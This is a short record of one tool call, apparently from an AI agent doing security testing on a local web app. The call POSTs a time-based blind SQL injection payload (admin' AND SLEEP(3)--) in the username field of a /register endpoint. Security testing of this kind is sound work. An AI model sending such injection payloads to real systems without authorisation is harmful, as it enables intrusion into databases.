# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对username字段执行时间盲注SLEEP(3)测试

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response delay for SLEEP payload","directly_call_identifier":"register_sqli_time_blind","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"error","method":"POST","post-params":"username=admin' AND SLEEP(3)--\u0026password=Test123!\u0026first_name=Test\u0026last_name=User\u0026email=test@test.com","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32834/register"},"human_readable_thought":"对username字段执行时间盲注SLEEP(3)测试"}
```

